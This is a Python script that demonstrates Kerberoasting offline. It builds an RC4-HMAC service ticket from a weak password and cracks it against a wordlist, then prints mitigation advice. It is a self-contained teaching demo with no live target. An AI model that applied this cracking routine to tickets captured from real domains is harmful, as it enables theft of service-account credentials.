#!/usr/bin/env python3
# The crackable CORE of Kerberoasting, no live DC required.
# A service ticket (TGS-REP) is encrypted with the service account's key.
# Here we build an RC4-HMAC ticket with a weak password and crack it offline.
# Needs: pip install pycryptodome
import hashlib, hmac, os
from Crypto.Hash import MD4
from Crypto.Cipher import ARC4
def ntlm(pw): return MD4.new(pw.encode('utf-16le')).digest()
def enc(key, mt, data):
    k1 = hmac.new(key, mt.to_bytes(4,'little'), hashlib.md5).digest(); conf = os.urandom(8)
    chk = hmac.new(k1, conf+data, hashlib.md5).digest(); k3 = hmac.new(k1, chk, hashlib.md5).digest()
    return chk + ARC4.new(k3).encrypt(conf+data)
def crack(key, mt, blob):
    chk, e = blob[:16], blob[16:]; k1 = hmac.new(key, mt.to_bytes(4,'little'), hashlib.md5).digest()
    k3 = hmac.new(k1, chk, hashlib.md5).digest(); d = ARC4.new(k3).decrypt(e)
    return hmac.new(k1, d, hashlib.md5).digest() == chk
SERVICE_PW = "Summer2023!"          # weak, human-chosen service password
tgs = enc(ntlm(SERVICE_PW), 2, b"PAC for svc_sql")
print("captured TGS-REP (hex head):", tgs[:12].hex())
for g in open('wordlist.txt').read().split():
    if crack(ntlm(g), 2, tgs):
        print("CRACKED service password:", g); break
print("fix: gMSA or 25+ char random password, AES only (no RC4)")
